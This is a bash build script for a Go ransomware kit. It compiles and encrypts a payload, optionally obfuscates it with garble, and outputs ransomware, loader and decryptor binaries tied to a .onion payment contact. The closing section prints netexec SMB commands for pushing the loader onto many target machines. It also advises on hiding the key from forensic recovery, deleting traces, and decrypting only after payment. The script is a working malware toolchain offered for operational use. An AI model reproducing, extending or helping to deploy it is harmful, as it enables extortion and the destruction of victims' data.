#!/usr/bin/env bash
set -euo pipefail

# ======================= Config =======================
ROOT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PAYLOAD_SRC="${ROOT_DIR}/payload/payload.go"
BUILD_DIR="${ROOT_DIR}/build"
PAYLOAD_BIN="${BUILD_DIR}/payload.bin"
LOADER_DIR="${ROOT_DIR}/cmd/loader"
RANSOM_DIR="${ROOT_DIR}/cmd/ransomware"
DECRYPT_DIR="${ROOT_DIR}/cmd/decryptor"
BUILDER_DIR="${ROOT_DIR}/cmd/builder"

GARBLE="${GARBLE:-garble}"
GO="${GO:-go}"

CONTACT_URL="${CONTACT_URL:-http://your-contact.onion/decrypt}"
TARGET_OS="${TARGET_OS:-}"
TARGET_ARCH="${TARGET_ARCH:-}"

# Default: do NOT embed the key. Set EMBED_KEY=1 for the legacy behavior.
EMBED_KEY="${EMBED_KEY:-0}"

# ======================= Helpers =======================
log()  { printf '\033[1;34m[build]\033[0m %s\n' "$*"; }
warn() { printf '\033[1;33m[warn]\033[0m  %s\n' "$*"; }
die()  { printf '\033[1;31m[error]\033[0m %s\n' "$*" >&2; exit 1; }
need() { command -v "$1" >/dev/null 2>&1 || die "missing: $1"; }

# ======================= Checks =======================
need "$GO"
[[ -f "$PAYLOAD_SRC" ]] || die "payload source not found: $PAYLOAD_SRC"
[[ -d "$LOADER_DIR"   ]] || die "loader dir not found: $LOADER_DIR"
[[ -d "$RANSOM_DIR"   ]] || die "ransomware dir not found: $RANSOM_DIR"
[[ -d "$DECRYPT_DIR"  ]] || die "decryptor dir not found: $DECRYPT_DIR"
[[ -d "$BUILDER_DIR"  ]] || die "builder dir not found: $BUILDER_DIR"

[[ -f "${RANSOM_DIR}/public_key.pem" ]] || die "public_key.pem not found in $RANSOM_DIR"

if ! command -v "$GARBLE" >/dev/null 2>&1; then
    warn "garble not found, falling back to plain go build"
    GARBLE=""
fi

mkdir -p "$BUILD_DIR"
rm -f "$PAYLOAD_BIN"

# ======================= Cross-compile env =======================
if [[ -n "$TARGET_OS"   ]]; then export GOOS="$TARGET_OS"; fi
if [[ -n "$TARGET_ARCH" ]]; then export GOARCH="$TARGET_ARCH"; fi

EXT=""
[[ "${GOOS:-$(go env GOOS)}" == "windows" ]] && EXT=".exe"

# ======================= 1. Compile payload =======================
log "compiling payload -> $PAYLOAD_BIN"
( cd "$(dirname "$PAYLOAD_SRC")" && "$GO" build -trimpath -ldflags "-s -w" -o "$PAYLOAD_BIN" . ) \
    || die "payload compile failed"

# ======================= 2. Run builder =======================
log "running builder (embed_key=${EMBED_KEY})"
( cd "$BUILDER_DIR" && "$GO" run builder.go \
    -payload   "$PAYLOAD_BIN" \
    -out       "$BUILD_DIR" \
    -contact   "$CONTACT_URL" \
    -garble    "$GARBLE" \
    -os        "$TARGET_OS" \
    -arch      "$TARGET_ARCH" \
    -embed-key "$EMBED_KEY" ) \
    || die "builder failed"

# ======================= 3. Sanity checks =======================
[[ -f "${BUILD_DIR}/packer.key" ]]              || die "packer.key missing"
[[ -f "${BUILD_DIR}/encrypted_payload.bin" ]]   || die "encrypted_payload.bin missing"
[[ -f "${BUILD_DIR}/ransomware${EXT}" ]]        || die "ransomware binary missing"
[[ -f "${BUILD_DIR}/decryptor${EXT}" ]]         || die "decryptor binary missing"
[[ -f "${BUILD_DIR}/loader${EXT}" ]]            || die "loader binary missing"

KEY="$(cat "${BUILD_DIR}/packer.key")"
[[ -n "$KEY" ]] || die "packer.key is empty"

# ======================= 4. Report =======================
log "build complete"
echo
echo "  packerKey  : $KEY"
echo "  fingerprint: $(grep -E '^fingerprint=' "${BUILD_DIR}/build.info" | cut -d= -f2)"
echo "  pubkey FP  : $(grep -E '^publicKeyFingerprint=' "${BUILD_DIR}/build.info" | cut -d= -f2)"
echo "  contact    : $CONTACT_URL"
echo "  embed_key  : $EMBED_KEY"
echo "  target     : ${GOOS:-$(go env GOOS)}/${GOARCH:-$(go env GOARCH)}"
echo
echo "  binaries:"
ls -lh "${BUILD_DIR}"/*"${EXT}" 2>/dev/null | awk '{printf "    %-40s %s\n", $9, $5}'
echo

if [[ "$EMBED_KEY" == "1" ]]; then
    echo "  WARNING: key EMBEDDED in binaries (legacy mode)."
    echo "           Anyone with a sample recovers the key with: strings | grep -E '^[0-9a-f]{32}$'"
    echo
    echo "  deploy:"
    echo "    netexec smb <targets> -x 'loader${EXT}'"
    echo "    (key already embedded, no argument needed)"
else
    echo "  OK: key NOT embedded (default)."
    echo "      The binary at rest does not leak the key."
    echo
    echo "  deploy (key via stdin at runtime):"
    echo "    echo '$KEY' | netexec smb <targets> -x 'loader${EXT}'"
    echo "    # or, if netexec does not support stdin per target:"
    echo "    #   netexec smb <targets> -x 'cmd /c echo $KEY | loader${EXT}'"
    echo
    echo "  NOTE: a memory dump DURING execution still captures the key."
    echo "        Mitigation: run the loader as fast as possible, delete %TEMP%\\payload.bin."
fi

echo
echo "  IMPORTANT:"
echo "    - Keep ${BUILD_DIR}/packer.key OFFLINE (0600). Without it, nobody decrypts."
echo "    - Keep private_key.pem OFFLINE. public_key.pem is embedded in the ransomware."
echo "    - README_RESTORE.txt contains FILE-ID + RSA-BLOB (packerKey encrypted with pubkey)."
echo "    - Post-payment: ./decryptor --readme <README> --private-key private_key.pem <target>"
echo